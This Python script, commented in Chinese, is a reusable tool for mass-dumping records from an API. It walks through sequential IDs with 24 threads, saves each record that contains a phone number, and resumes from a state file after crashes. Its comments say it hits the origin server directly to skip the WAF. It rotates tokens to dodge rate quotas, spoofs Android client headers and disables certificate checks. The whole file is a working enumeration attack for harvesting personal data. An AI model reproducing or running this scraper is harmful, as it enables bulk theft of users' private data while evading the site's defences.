#!/usr/bin/env python3
"""可复制骨架：源站直连 + 多线程 + 断点续扫 + 单写者落盘。

改动点集中在 CONFIG 区。用法：python concurrent_dump.py
崩了直接重跑，从 state 文件续。

铁律：此脚本是唯一写 OUT_JSON 的进程。别的采集器要用同一份数据，
读完内存合并，不要另起一个写者（否则 .tmp 互删，FileNotFoundError）。
"""
import json
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path

import requests
import urllib3

urllib3.disable_warnings()

# ============================== CONFIG ==============================
ORIGIN = "https://<ORIGIN_IP>"          # 第一步验证过的源站，无 WAF
PATH = "/api/<resource>/info"           # 单对象读取端点
ID_KEY = "id"                           # 请求体里的 id 字段名
RESP_ID_PATH = ("data", "id")           # 响应里 id 的路径
RESP_KEY_PATH = ("data", "phone")       # 判定「有对象」的关键字段，换成你的
TOKENS = ["<TOKEN1>", "<TOKEN2>"]        # 多 token 轮换，分摊配额
HEADERS = {
    "User-Agent": "okhttp/4.12",
    "version": "1.0.0",
    "system": "android",
    "Origin": "https://<MAIN_HOST>",
    "Referer": "https://<MAIN_HOST>/",
    "Content-Type": "application/json",
}
OUT_DIR = Path("./out")
START_ID = 0                             # 0 = 自动从已有数据 max+1 起
THREADS = 24
BATCH = 2000
MILESTONE = 10000                        # 每 N 条存一个里程碑快照；0 = 不存
MAX_BATCHES = 500
# ====================================================================

OUT_JSON = OUT_DIR / "dataset_latest.json"
STATE = OUT_DIR / "dump_state.json"
OUT_DIR.mkdir(parents=True, exist_ok=True)

_local = threading.local()


def sess():
    if not hasattr(_local, "s"):
        s = requests.Session()
        s.verify = False
        h = dict(HEADERS)
        h["device"] = str(uuid.uuid4())
        h["Authorization"] = "Bearer " + TOKENS[hash(threading.get_ident()) % len(TOKENS)]
        s.headers.update(h)
        _local.s = s
    return _local.s


def dig(obj, path):
    cur = obj
    for k in path:
        if not isinstance(cur, dict):
            return None
        cur = cur.get(k)
    return cur


def fetch(uid):
    try:
        r = sess().post(ORIGIN + PATH, json={ID_KEY: uid}, timeout=12)
        j = r.json()
        if j.get("code") != 200:
            return uid, None
        if not dig(j, RESP_KEY_PATH):            # 关键字段为空 = 该 id 不存在
            return uid, None
        return uid, j.get("data")
    except Exception:
        return uid, None


rows = {}
if OUT_JSON.exists():
    for u in json.loads(OUT_JSON.read_text()):
        rows[int(u["id"])] = u
next_id = START_ID or (max(rows) + 1 if rows else 1)
if STATE.exists():
    next_id = int(json.loads(STATE.read_text()).get("next", next_id))

print(f"start={next_id} existing={len(rows)} threads={THREADS}", flush=True)


def save(nid):
    vals = list(rows.values())
    tmp = OUT_JSON.with_suffix(".json.tmp")
    tmp.write_text(json.dumps(vals, ensure_ascii=False, indent=2))
    tmp.replace(OUT_JSON)                        # 单写者前提下安全
    if MILESTONE and 0 < len(vals) % MILESTONE < BATCH:
        snap = OUT_DIR / f"dataset_{len(vals)}.json"
        if not snap.exists():
            snap.write_text(json.dumps(vals, ensure_ascii=False, indent=2))
    STATE.write_text(json.dumps({"next": nid, "updated": time.time()}))


t0, done, hits = time.time(), 0, 0
for _ in range(MAX_BATCHES):
    batch = list(range(next_id, next_id + BATCH))
    next_id += BATCH
    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        for f in as_completed({ex.submit(fetch, u): u for u in batch}):
            uid, rec = f.result()
            done += 1
            if rec:
                rows[int(rec["id"])] = rec
                hits += 1
    save(next_id)
    rate = done / max(time.time() - t0, 0.001)
    print(f"next={next_id} total={len(rows)} hits={hits} {rate:.1f}/s", flush=True)
    # 连续 4 万零命中只是「前向疑似到边界」，仍需扫历史区间才能下全量结论
    if hits == 0 and done >= 40000:
        print("EMPTY_RUN — 前向疑似到边界，仍需扫历史区间确认", flush=True)
        break

save(next_id)
print("FINAL", len(rows), "next", next_id)
